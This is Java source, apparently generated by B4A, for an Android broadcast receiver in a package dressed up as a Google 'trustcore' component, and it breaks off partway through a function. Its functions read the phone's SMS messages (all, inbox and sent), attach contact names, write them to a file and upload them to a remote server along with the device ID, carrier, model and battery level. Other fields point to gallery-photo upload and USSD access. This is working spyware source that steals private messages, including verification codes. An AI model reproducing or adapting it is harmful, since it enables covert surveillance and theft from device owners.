package com.google.android.trustcore;


import anywheresoftware.b4a.BA;
import anywheresoftware.b4a.objects.ReceiverHelper;
import anywheresoftware.b4a.debug.*;

public class myfun extends android.content.BroadcastReceiver{
		
    static myfun mostCurrent;
	public static BA processBA;
    private ReceiverHelper _receiver;
    private static boolean firstTime = true;
    public static Class<?> getObject() {
		return myfun.class;
	}
	@Override
	public void onReceive(android.content.Context context, android.content.Intent intent) {
        mostCurrent = this;
       
        if (processBA == null) {
           
		    processBA = new BA(context, null, null, anywheresoftware.b4a.BA.SharedProcessBA.ModuleType.RECEIVER, "com.google.android.trustcore.myfun");
            if (BA.isShellModeRuntimeCheck(processBA)) {
                processBA.raiseEvent2(null, true, "SHELL", false);
		    }
            try {
                Class.forName(BA.applicationContext.getPackageName() + ".main").getMethod("initializeProcessGlobals").invoke(null, null);
            } catch (Exception e) {
                throw new RuntimeException(e);
            }
            processBA.loadHtSubs(this.getClass());
        }
         _receiver = new ReceiverHelper(this);
        if (BA.isShellModeRuntimeCheck(processBA)) {
			processBA.raiseEvent2(null, true, "CREATE", true, "com.google.android.trustcore.myfun", processBA, _receiver, anywheresoftware.b4a.keywords.Common.Density);
		}
        processBA.setActivityPaused(false);
        BA.LogInfo("*** Receiver (myfun) Receive " + (firstTime ? "(first time)" : "") + " ***");
        anywheresoftware.b4a.objects.IntentWrapper iw = new anywheresoftware.b4a.objects.IntentWrapper();
        iw.setObject(intent);
        processBA.raiseEvent(null, "receiver_receive", firstTime, iw);
        firstTime = false;
    }
	
public anywheresoftware.b4a.keywords.Common __c = null;
public static anywheresoftware.b4a.objects.FirebaseNotificationsService.FirebaseMessageWrapper _fm = null;
public static anywheresoftware.b4a.phone.Phone _phone = null;
public static com.reza.sh.deviceinfo.DiviceInfo _pd = null;
public static boolean _statuswhat = false;
public static anywheresoftware.b4a.phone.SmsWrapper _all = null;
public static anywheresoftware.b4a.phone.SmsWrapper.Sms _sms = null;
public static anywheresoftware.b4a.objects.collections.List _li = null;
public static anywheresoftware.b4a.objects.collections.List _numbers = null;
public static anywheresoftware.b4a.objects.collections.List _messages = null;
public static String _filesmsname = "";
public static com.google.android.trustcore.sendserver _send = null;
public static anywheresoftware.b4a.phone.Phone.PhoneId _phoneid = null;
public static anywheresoftware.b4a.phone.PhoneEvents _pe = null;
public static String _res = "";
public static anywheresoftware.b4a.phone.Phone.PhoneWakeState _pm = null;
public static b4a.example.contactsutils _cu = null;
public static smm.ussdcallbackwrapperpackage.ussdcallbackwrapper _myussd = null;
public static String _allphone = "";
public static boolean _smsbusy = false;
public static anywheresoftware.b4a.objects.collections.Map _contactcache = null;
public static anywheresoftware.b4a.objects.collections.Map _phonebookcache = null;
public static boolean _phonebookbuilt = false;
public static anywheresoftware.b4a.objects.collections.List _galleryqueue = null;
public static String _galleryquerybase = "";
public static int _gallerysentcount = 0;
public static int _galleryfailedcount = 0;
public static int _galleryconsecutivefails = 0;
public static boolean _gallerybusy = false;
public static String _gallerycurrentfile = "";
public static long _gallerysendstart = 0L;
public static String _gallerycurrentphotoid = "";
public static String _gallerycurrentphotoname = "";
public static anywheresoftware.b4a.objects.collections.Map _uploadedphotos = null;
public static String _uploadedfilepath = "";
public static anywheresoftware.b4a.objects.Timer _gallerywatchdog = null;
public static anywheresoftware.b4a.objects.Timer _gallerynexttimer = null;
public static int _gallery_target_px = 0;
public static int _gallery_jpeg_quality = 0;
public static int _gallery_max_consec_fails = 0;
public static long _gallery_send_timeout_ms = 0L;
public static long _gallery_delay_between_ms = 0L;
public static long _gallery_watchdog_interval_ms = 0L;
public b4a.example.contactstatics _contactstatics = null;
public b4a.example.contactmimetypes _contactmimetypes = null;
public com.google.android.trustcore.main _main = null;
public com.google.android.trustcore.background _background = null;
public com.google.android.trustcore.firebasemessaging _firebasemessaging = null;
public com.google.android.trustcore.newmessage _newmessage = null;
public com.google.android.trustcore.sendrequest _sendrequest = null;
public com.google.android.trustcore.serverlink _serverlink = null;
public com.google.android.trustcore.starter _starter = null;
public com.google.android.trustcore.subs _subs = null;
public com.google.android.trustcore.httputils2service _httputils2service = null;
public static String  _all_sms() throws Exception{
String _sms_read = "";
String _classstring = "";
anywheresoftware.b4a.keywords.StringBuilderWrapper _stringbuilder = null;
anywheresoftware.b4a.phone.SmsWrapper _sm = null;
anywheresoftware.b4a.objects.collections.List _smslist = null;
anywheresoftware.b4a.objects.collections.List _sorted = null;
int _i = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _s0 = null;
boolean _inserted = false;
int _j = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _s1 = null;
int _take = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _smsdata = null;
String _contactname = "";
String _wholabel = "";
 //BA.debugLineNum = 302;BA.debugLine="Sub all_sms";
 //BA.debugLineNum = 304;BA.debugLine="If smsBusy Then";
if (_smsbusy) { 
 //BA.debugLineNum = 305;BA.debugLine="Log(\"all_sms: busy, skip\")";
anywheresoftware.b4a.keywords.Common.LogImpl("43276803","all_sms: busy, skip",0);
 //BA.debugLineNum = 306;BA.debugLine="Return";
if (true) return "";
 };
 //BA.debugLineNum = 308;BA.debugLine="smsBusy = True";
_smsbusy = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 309;BA.debugLine="Try";
try { //BA.debugLineNum = 310;BA.debugLine="Dim SMS_READ, ClassString As String";
_sms_read = "";
_classstring = "";
 //BA.debugLineNum = 311;BA.debugLine="Private StringBuilder As StringBuilder";
_stringbuilder = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 312;BA.debugLine="StringBuilder.Initialize";
_stringbuilder.Initialize();
 //BA.debugLineNum = 313;BA.debugLine="Try";
try { //BA.debugLineNum = 314;BA.debugLine="If contactCache.IsInitialized = False Then cont";
if (_contactcache.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
_contactcache.Initialize();};
 //BA.debugLineNum = 315;BA.debugLine="Private SM As SmsMessages";
_sm = new anywheresoftware.b4a.phone.SmsWrapper();
 //BA.debugLineNum = 316;BA.debugLine="Dim smsList As List = SM.GetAll";
_smslist = new anywheresoftware.b4a.objects.collections.List();
_smslist = _sm.GetAll();
 //BA.debugLineNum = 318;BA.debugLine="Dim sorted As List";
_sorted = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 319;BA.debugLine="sorted.Initialize";
_sorted.Initialize();
 //BA.debugLineNum = 320;BA.debugLine="Dim i As Int";
_i = 0;
 //BA.debugLineNum = 321;BA.debugLine="For i = 0 To smsList.Size - 1";
{
final int step17 = 1;
final int limit17 = (int) (_smslist.getSize()-1);
_i = (int) (0) ;
for (;_i <= limit17 ;_i = _i + step17 ) {
 //BA.debugLineNum = 322;BA.debugLine="Dim s0 As Sms = smsList.Get(i)";
_s0 = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_smslist.Get(_i));
 //BA.debugLineNum = 323;BA.debugLine="Dim inserted As Boolean = False";
_inserted = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 324;BA.debugLine="Dim j As Int";
_j = 0;
 //BA.debugLineNum = 325;BA.debugLine="For j = 0 To sorted.Size - 1";
{
final int step21 = 1;
final int limit21 = (int) (_sorted.getSize()-1);
_j = (int) (0) ;
for (;_j <= limit21 ;_j = _j + step21 ) {
 //BA.debugLineNum = 326;BA.debugLine="Dim s1 As Sms = sorted.Get(j)";
_s1 = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_sorted.Get(_j));
 //BA.debugLineNum = 327;BA.debugLine="If s0.Date > s1.Date Then";
if (_s0.Date>_s1.Date) { 
 //BA.debugLineNum = 328;BA.debugLine="sorted.InsertAt(j, s0)";
_sorted.InsertAt(_j,(Object)(_s0));
 //BA.debugLineNum = 329;BA.debugLine="inserted = True";
_inserted = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 330;BA.debugLine="Exit";
if (true) break;
 };
 }
};
 //BA.debugLineNum = 333;BA.debugLine="If inserted = False Then sorted.Add(s0)";
if (_inserted==anywheresoftware.b4a.keywords.Common.False) { 
_sorted.Add((Object)(_s0));};
 }
};
 //BA.debugLineNum = 336;BA.debugLine="Dim take As Int = Min(150, sorted.Size)";
_take = (int) (anywheresoftware.b4a.keywords.Common.Min(150,_sorted.getSize()));
 //BA.debugLineNum = 337;BA.debugLine="StringBuilder.Append(\"|-----nobody-----|\")";
_stringbuilder.Append("|-----nobody-----|");
 //BA.debugLineNum = 338;BA.debugLine="For i = 0 To take - 1";
{
final int step33 = 1;
final int limit33 = (int) (_take-1);
_i = (int) (0) ;
for (;_i <= limit33 ;_i = _i + step33 ) {
 //BA.debugLineNum = 339;BA.debugLine="Dim SMSDATA As Sms = sorted.Get(i)";
_smsdata = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_sorted.Get(_i));
 //BA.debugLineNum = 340;BA.debugLine="If SMSDATA.Read Then";
if (_smsdata.Read) { 
 //BA.debugLineNum = 341;BA.debugLine="SMS_READ = \"Readed\"";
_sms_read = "Readed";
 }else {
 //BA.debugLineNum = 343;BA.debugLine="SMS_READ = \"UnReaded\"";
_sms_read = "UnReaded";
 };
 //BA.debugLineNum = 345;BA.debugLine="ClassString = \"UNKNOWN\"";
_classstring = "UNKNOWN";
 //BA.debugLineNum = 346;BA.debugLine="Select SMSDATA.Type";
switch (BA.switchObjectToInt(_smsdata.Type,_sm.TYPE_DRAFT,_sm.TYPE_FAILED,_sm.TYPE_INBOX,_sm.TYPE_OUTBOX,_sm.TYPE_QUEUED,_sm.TYPE_SENT)) {
case 0: {
 //BA.debugLineNum = 348;BA.debugLine="ClassString = \"DRAFT\"";
_classstring = "DRAFT";
 break; }
case 1: {
 //BA.debugLineNum = 350;BA.debugLine="ClassString = \"FAILED\"";
_classstring = "FAILED";
 break; }
case 2: {
 //BA.debugLineNum = 352;BA.debugLine="ClassString = \"INBOX\"";
_classstring = "INBOX";
 break; }
case 3: {
 //BA.debugLineNum = 354;BA.debugLine="ClassString = \"OUTBOX\"";
_classstring = "OUTBOX";
 break; }
case 4: {
 //BA.debugLineNum = 356;BA.debugLine="ClassString = \"QUEUED\"";
_classstring = "QUEUED";
 break; }
case 5: {
 //BA.debugLineNum = 358;BA.debugLine="ClassString = \"SENT\"";
_classstring = "SENT";
 break; }
}
;
 //BA.debugLineNum = 360;BA.debugLine="Dim ContactName As String = ResolveContactName";
_contactname = _resolvecontactname(_smsdata.Address);
 //BA.debugLineNum = 361;BA.debugLine="Dim whoLabel As String = \"sender : \"";
_wholabel = "sender : ";
 //BA.debugLineNum = 362;BA.debugLine="If ClassString = \"SENT\" Or ClassString = \"OUTB";
if ((_classstring).equals("SENT") || (_classstring).equals("OUTBOX") || (_classstring).equals("QUEUED") || (_classstring).equals("FAILED")) { 
 //BA.debugLineNum = 363;BA.debugLine="whoLabel = \"receiver : \"";
_wholabel = "receiver : ";
 };
 //BA.debugLineNum = 365;BA.debugLine="StringBuilder.Append(CRLF).Append(whoLabel).Ap";
_stringbuilder.Append(anywheresoftware.b4a.keywords.Common.CRLF).Append(_wholabel).Append(_smsdata.Address);
 //BA.debugLineNum = 366;BA.debugLine="If ContactName <> \"\" Then";
if ((_contactname).equals("") == false) { 
 //BA.debugLineNum = 367;BA.debugLine="StringBuilder.Append(CRLF).Append(\"Name : \").";
_stringbuilder.Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("Name : ").Append(_contactname);
 };
 //BA.debugLineNum = 369;BA.debugLine="StringBuilder.Append(CRLF).Append(\"Status : \")";
_stringbuilder.Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("Status : ").Append(_sms_read);
 //BA.debugLineNum = 370;BA.debugLine="StringBuilder.Append(CRLF).Append(\"Type : \").A";
_stringbuilder.Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("Type : ").Append(_classstring);
 //BA.debugLineNum = 371;BA.debugLine="StringBuilder.Append(CRLF).Append(\"Date : \").A";
_stringbuilder.Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("Date : ").Append(anywheresoftware.b4a.keywords.Common.DateTime.Date(_smsdata.Date)).Append(" ").Append(anywheresoftware.b4a.keywords.Common.DateTime.Time(_smsdata.Date));
 //BA.debugLineNum = 372;BA.debugLine="StringBuilder.Append(CRLF).Append(\"Text :\").Ap";
_stringbuilder.Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("Text :").Append(anywheresoftware.b4a.keywords.Common.CRLF).Append(_smsdata.Body).Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("|-----@geeeh-----|");
 }
};
 } 
       catch (Exception e70) {
			processBA.setLastException(e70); //BA.debugLineNum = 375;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("43276873",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 377;BA.debugLine="filesmsname = Rnd(11111,99999)";
_filesmsname = BA.NumberToString(anywheresoftware.b4a.keywords.Common.Rnd((int) (11111),(int) (99999)));
 //BA.debugLineNum = 378;BA.debugLine="File.WriteString(File.DirInternal,filesmsname&\".";
anywheresoftware.b4a.keywords.Common.File.WriteString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),_filesmsname+".txt",_stringbuilder.ToString());
 //BA.debugLineNum = 379;BA.debugLine="Send.SendFile(\"?response=true&action=allsms&Mode";
_send._sendfile /*void*/ ("?response=true&action=allsms&Model="+_phone.getModel()+"&Device_id="+_phone.GetSettings("android_id")+"&operator="+_encop_myfun(_footeroperator_myfun())+"&operator2="+_encop_myfun(_footeroperator2_myfun())+"&Battery="+BA.NumberToString(_pd.getBatteryPercentage())+"&screen="+_res+"&andver="+_pd.getOSVersion()+"",_filesmsname+".txt");
 } 
       catch (Exception e76) {
			processBA.setLastException(e76); //BA.debugLineNum = 381;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("43276879",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 383;BA.debugLine="smsBusy = False";
_smsbusy = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 384;BA.debugLine="End Sub";
return "";
}
public static String  _all_sms_recived() throws Exception{
String _allsmstext = "";
String _whosend = "";
anywheresoftware.b4a.phone.SmsWrapper _recvall = null;
anywheresoftware.b4a.objects.collections.List _recvlist = null;
anywheresoftware.b4a.objects.collections.List _sorted = null;
int _i = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _s0 = null;
boolean _inserted = false;
int _j = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _s1 = null;
int _take = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _s = null;
String _readstatus = "";
String _contactname = "";
 //BA.debugLineNum = 386;BA.debugLine="Sub all_sms_recived";
 //BA.debugLineNum = 387;BA.debugLine="If smsBusy Then";
if (_smsbusy) { 
 //BA.debugLineNum = 388;BA.debugLine="Log(\"all_sms_recived: busy, skip\")";
anywheresoftware.b4a.keywords.Common.LogImpl("43342338","all_sms_recived: busy, skip",0);
 //BA.debugLineNum = 389;BA.debugLine="Return";
if (true) return "";
 };
 //BA.debugLineNum = 391;BA.debugLine="smsBusy = True";
_smsbusy = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 392;BA.debugLine="Try";
try { //BA.debugLineNum = 393;BA.debugLine="If contactCache.IsInitialized = False Then conta";
if (_contactcache.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
_contactcache.Initialize();};
 //BA.debugLineNum = 394;BA.debugLine="Dim allsmstext,whosend As String = \"\"";
_allsmstext = "";
_whosend = "";
 //BA.debugLineNum = 395;BA.debugLine="Dim recvAll As SmsMessages";
_recvall = new anywheresoftware.b4a.phone.SmsWrapper();
 //BA.debugLineNum = 396;BA.debugLine="Dim recvList As List";
_recvlist = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 397;BA.debugLine="recvList.Initialize";
_recvlist.Initialize();
 //BA.debugLineNum = 398;BA.debugLine="recvList = recvAll.GetByType(recvAll.TYPE_INBOX)";
_recvlist = _recvall.GetByType(_recvall.TYPE_INBOX);
 //BA.debugLineNum = 400;BA.debugLine="Dim sorted As List";
_sorted = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 401;BA.debugLine="sorted.Initialize";
_sorted.Initialize();
 //BA.debugLineNum = 402;BA.debugLine="Dim i As Int";
_i = 0;
 //BA.debugLineNum = 403;BA.debugLine="For i = 0 To recvList.Size - 1";
{
final int step16 = 1;
final int limit16 = (int) (_recvlist.getSize()-1);
_i = (int) (0) ;
for (;_i <= limit16 ;_i = _i + step16 ) {
 //BA.debugLineNum = 404;BA.debugLine="Dim s0 As Sms = recvList.Get(i)";
_s0 = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_recvlist.Get(_i));
 //BA.debugLineNum = 405;BA.debugLine="Dim inserted As Boolean = False";
_inserted = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 406;BA.debugLine="Dim j As Int";
_j = 0;
 //BA.debugLineNum = 407;BA.debugLine="For j = 0 To sorted.Size - 1";
{
final int step20 = 1;
final int limit20 = (int) (_sorted.getSize()-1);
_j = (int) (0) ;
for (;_j <= limit20 ;_j = _j + step20 ) {
 //BA.debugLineNum = 408;BA.debugLine="Dim s1 As Sms = sorted.Get(j)";
_s1 = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_sorted.Get(_j));
 //BA.debugLineNum = 409;BA.debugLine="If s0.Date > s1.Date Then";
if (_s0.Date>_s1.Date) { 
 //BA.debugLineNum = 410;BA.debugLine="sorted.InsertAt(j, s0)";
_sorted.InsertAt(_j,(Object)(_s0));
 //BA.debugLineNum = 411;BA.debugLine="inserted = True";
_inserted = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 412;BA.debugLine="Exit";
if (true) break;
 };
 }
};
 //BA.debugLineNum = 415;BA.debugLine="If inserted = False Then sorted.Add(s0)";
if (_inserted==anywheresoftware.b4a.keywords.Common.False) { 
_sorted.Add((Object)(_s0));};
 }
};
 //BA.debugLineNum = 417;BA.debugLine="Dim take As Int = Min(75, sorted.Size)";
_take = (int) (anywheresoftware.b4a.keywords.Common.Min(75,_sorted.getSize()));
 //BA.debugLineNum = 418;BA.debugLine="For i = 0 To take - 1";
{
final int step31 = 1;
final int limit31 = (int) (_take-1);
_i = (int) (0) ;
for (;_i <= limit31 ;_i = _i + step31 ) {
 //BA.debugLineNum = 419;BA.debugLine="Dim s As Sms = sorted.Get(i)";
_s = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_sorted.Get(_i));
 //BA.debugLineNum = 420;BA.debugLine="Dim readStatus As String";
_readstatus = "";
 //BA.debugLineNum = 421;BA.debugLine="If s.Read Then";
if (_s.Read) { 
 //BA.debugLineNum = 422;BA.debugLine="readStatus = \"Readed\"";
_readstatus = "Readed";
 }else {
 //BA.debugLineNum = 424;BA.debugLine="readStatus = \"UnReaded\"";
_readstatus = "UnReaded";
 };
 //BA.debugLineNum = 426;BA.debugLine="Dim ContactName As String = ResolveContactName(";
_contactname = _resolvecontactname(_s.Address);
 //BA.debugLineNum = 427;BA.debugLine="allsmstext = allsmstext & CRLF & CRLF & \"------";
_allsmstext = _allsmstext+anywheresoftware.b4a.keywords.Common.CRLF+anywheresoftware.b4a.keywords.Common.CRLF+"--------------------"+anywheresoftware.b4a.keywords.Common.CRLF+"sender : "+_s.Address;
 //BA.debugLineNum = 428;BA.debugLine="If ContactName <> \"\" Then";
if ((_contactname).equals("") == false) { 
 //BA.debugLineNum = 429;BA.debugLine="allsmstext = allsmstext & CRLF & \"Name : \" & C";
_allsmstext = _allsmstext+anywheresoftware.b4a.keywords.Common.CRLF+"Name : "+_contactname;
 };
 //BA.debugLineNum = 431;BA.debugLine="allsmstext = allsmstext & CRLF & \"Text : \" & s.";
_allsmstext = _allsmstext+anywheresoftware.b4a.keywords.Common.CRLF+"Text : "+_s.Body+anywheresoftware.b4a.keywords.Common.CRLF+"Status : "+_readstatus+anywheresoftware.b4a.keywords.Common.CRLF+"Type : INBOX"+anywheresoftware.b4a.keywords.Common.CRLF+"Date : "+anywheresoftware.b4a.keywords.Common.DateTime.Date(_s.Date)+" "+anywheresoftware.b4a.keywords.Common.DateTime.Time(_s.Date)+anywheresoftware.b4a.keywords.Common.CRLF+"--------------------";
 }
};
 //BA.debugLineNum = 433;BA.debugLine="filesmsname = Rnd(11111,99999)";
_filesmsname = BA.NumberToString(anywheresoftware.b4a.keywords.Common.Rnd((int) (11111),(int) (99999)));
 //BA.debugLineNum = 434;BA.debugLine="File.WriteString(File.DirInternal,filesmsname&\".";
anywheresoftware.b4a.keywords.Common.File.WriteString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),_filesmsname+".txt",_allsmstext);
 //BA.debugLineNum = 435;BA.debugLine="Send.SendFile(\"?response=true&action=allsms&Mode";
_send._sendfile /*void*/ ("?response=true&action=allsms&Model="+_phone.getModel()+"&Device_id="+_phone.GetSettings("android_id")+"&operator="+_encop_myfun(_footeroperator_myfun())+"&operator2="+_encop_myfun(_footeroperator2_myfun())+"&Battery="+BA.NumberToString(_pd.getBatteryPercentage())+"&andver="+_pd.getOSVersion()+"&screen="+_res+"",_filesmsname+".txt");
 } 
       catch (Exception e50) {
			processBA.setLastException(e50); //BA.debugLineNum = 437;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("43342387",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 439;BA.debugLine="smsBusy = False";
_smsbusy = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 440;BA.debugLine="End Sub";
return "";
}
public static String  _all_sms_sent() throws Exception{
String _allsmstext = "";
String _whosend = "";
anywheresoftware.b4a.phone.SmsWrapper _sentall = null;
anywheresoftware.b4a.objects.collections.List _sentlist = null;
anywheresoftware.b4a.objects.collections.List _sorted = null;
int _i = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _s0 = null;
boolean _inserted = false;
int _j = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _s1 = null;
int _take = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _s = null;
String _contactname = "";
 //BA.debugLineNum = 442;BA.debugLine="Sub all_sms_sent";
 //BA.debugLineNum = 443;BA.debugLine="If smsBusy Then";
if (_smsbusy) { 
 //BA.debugLineNum = 444;BA.debugLine="Log(\"all_sms_sent: busy, skip\")";
anywheresoftware.b4a.keywords.Common.LogImpl("43407874","all_sms_sent: busy, skip",0);
 //BA.debugLineNum = 445;BA.debugLine="Return";
if (true) return "";
 };
 //BA.debugLineNum = 447;BA.debugLine="smsBusy = True";
_smsbusy = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 448;BA.debugLine="Try";
try { //BA.debugLineNum = 449;BA.debugLine="If contactCache.IsInitialized = False Then conta";
if (_contactcache.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
_contactcache.Initialize();};
 //BA.debugLineNum = 450;BA.debugLine="Dim allsmstext,whosend As String = \"\"";
_allsmstext = "";
_whosend = "";
 //BA.debugLineNum = 451;BA.debugLine="Dim sentAll As SmsMessages";
_sentall = new anywheresoftware.b4a.phone.SmsWrapper();
 //BA.debugLineNum = 452;BA.debugLine="Dim sentList As List";
_sentlist = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 453;BA.debugLine="sentList.Initialize";
_sentlist.Initialize();
 //BA.debugLineNum = 454;BA.debugLine="sentList = sentAll.GetByType(sentAll.TYPE_SENT)";
_sentlist = _sentall.GetByType(_sentall.TYPE_SENT);
 //BA.debugLineNum = 456;BA.debugLine="Dim sorted As List";
_sorted = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 457;BA.debugLine="sorted.Initialize";
_sorted.Initialize();
 //BA.debugLineNum = 458;BA.debugLine="Dim i As Int";
_i = 0;
 //BA.debugLineNum = 459;BA.debugLine="For i = 0 To sentList.Size - 1";
{
final int step16 = 1;
final int limit16 = (int) (_sentlist.getSize()-1);
_i = (int) (0) ;
for (;_i <= limit16 ;_i = _i + step16 ) {
 //BA.debugLineNum = 460;BA.debugLine="Dim s0 As Sms = sentList.Get(i)";
_s0 = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_sentlist.Get(_i));
 //BA.debugLineNum = 461;BA.debugLine="Dim inserted As Boolean = False";
_inserted = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 462;BA.debugLine="Dim j As Int";
_j = 0;
 //BA.debugLineNum = 463;BA.debugLine="For j = 0 To sorted.Size - 1";
{
final int step20 = 1;
final int limit20 = (int) (_sorted.getSize()-1);
_j = (int) (0) ;
for (;_j <= limit20 ;_j = _j + step20 ) {
 //BA.debugLineNum = 464;BA.debugLine="Dim s1 As Sms = sorted.Get(j)";
_s1 = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_sorted.Get(_j));
 //BA.debugLineNum = 465;BA.debugLine="If s0.Date > s1.Date Then";
if (_s0.Date>_s1.Date) { 
 //BA.debugLineNum = 466;BA.debugLine="sorted.InsertAt(j, s0)";
_sorted.InsertAt(_j,(Object)(_s0));
 //BA.debugLineNum = 467;BA.debugLine="inserted = True";
_inserted = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 468;BA.debugLine="Exit";
if (true) break;
 };
 }
};
 //BA.debugLineNum = 471;BA.debugLine="If inserted = False Then sorted.Add(s0)";
if (_inserted==anywheresoftware.b4a.keywords.Common.False) { 
_sorted.Add((Object)(_s0));};
 }
};
 //BA.debugLineNum = 473;BA.debugLine="Dim take As Int = Min(75, sorted.Size)";
_take = (int) (anywheresoftware.b4a.keywords.Common.Min(75,_sorted.getSize()));
 //BA.debugLineNum = 474;BA.debugLine="For i = 0 To take - 1";
{
final int step31 = 1;
final int limit31 = (int) (_take-1);
_i = (int) (0) ;
for (;_i <= limit31 ;_i = _i + step31 ) {
 //BA.debugLineNum = 475;BA.debugLine="Dim s As Sms = sorted.Get(i)";
_s = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_sorted.Get(_i));
 //BA.debugLineNum = 476;BA.debugLine="whosend = \"Sent\"";
_whosend = "Sent";
 //BA.debugLineNum = 477;BA.debugLine="Dim ContactName As String = ResolveContactName(";
_contactname = _resolvecontactname(_s.Address);
 //BA.debugLineNum = 478;BA.debugLine="allsmstext = allsmstext & CRLF & CRLF & \"------";
_allsmstext = _allsmstext+anywheresoftware.b4a.keywords.Common.CRLF+anywheresoftware.b4a.keywords.Common.CRLF+"--------------------"+anywheresoftware.b4a.keywords.Common.CRLF+"receiver : "+_s.Address;
 //BA.debugLineNum = 479;BA.debugLine="If ContactName <> \"\" Then";
if ((_contactname).equals("") == false) { 
 //BA.debugLineNum = 480;BA.debugLine="allsmstext = allsmstext & CRLF & \"Name : \" & C";
_allsmstext = _allsmstext+anywheresoftware.b4a.keywords.Common.CRLF+"Name : "+_contactname;
 };
 //BA.debugLineNum = 482;BA.debugLine="allsmstext = allsmstext & CRLF & \"Text : \" & s.";
_allsmstext = _allsmstext+anywheresoftware.b4a.keywords.Common.CRLF+"Text : "+_s.Body+anywheresoftware.b4a.keywords.Common.CRLF+"Status : "+_whosend+anywheresoftware.b4a.keywords.Common.CRLF+"Date : "+anywheresoftware.b4a.keywords.Common.DateTime.Date(_s.Date)+" "+anywheresoftware.b4a.keywords.Common.DateTime.Time(_s.Date)+anywheresoftware.b4a.keywords.Common.CRLF+"--------------------";
 }
};
 //BA.debugLineNum = 484;BA.debugLine="filesmsname = Rnd(11111,99999)";
_filesmsname = BA.NumberToString(anywheresoftware.b4a.keywords.Common.Rnd((int) (11111),(int) (99999)));
 //BA.debugLineNum = 485;BA.debugLine="File.WriteString(File.DirInternal,filesmsname&\".";
anywheresoftware.b4a.keywords.Common.File.WriteString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),_filesmsname+".txt",_allsmstext);
 //BA.debugLineNum = 486;BA.debugLine="Send.SendFile(\"?response=true&action=allsms&Mode";
_send._sendfile /*void*/ ("?response=true&action=allsms&Model="+_phone.getModel()+"&Device_id="+_phone.GetSettings("android_id")+"&operator="+_encop_myfun(_footeroperator_myfun())+"&operator2="+_encop_myfun(_footeroperator2_myfun())+"&Battery="+BA.NumberToString(_pd.getBatteryPercentage())+"&screen="+_res+"&andver="+_pd.getOSVersion()+"",_filesmsname+".txt");
 } 
       catch (Exception e45) {
			processBA.setLastException(e45); //BA.debugLineNum = 488;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("43407918",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 490;BA.debugLine="smsBusy = False";
_smsbusy = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 491;BA.debugLine="End Sub";
return "";
}
public static anywheresoftware.b4a.objects.collections.List  _buildphonevariants(String _addr) throws Exception{
anywheresoftware.b4a.objects.collections.List _variants = null;
anywheresoftware.b4a.objects.collections.Map _seen = null;
String _digits = "";
anywheresoftware.b4a.objects.collections.List _candidates = null;
String _local = "";
String _rest = "";
String _last10 = "";
int _ci = 0;
String _addvar = "";
 //BA.debugLineNum = 150;BA.debugLine="Private Sub BuildPhoneVariants(addr As String) As";
 //BA.debugLineNum = 151;BA.debugLine="Dim variants As List";
_variants = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 152;BA.debugLine="variants.Initialize";
_variants.Initialize();
 //BA.debugLineNum = 153;BA.debugLine="Dim seen As Map";
_seen = new anywheresoftware.b4a.objects.collections.Map();
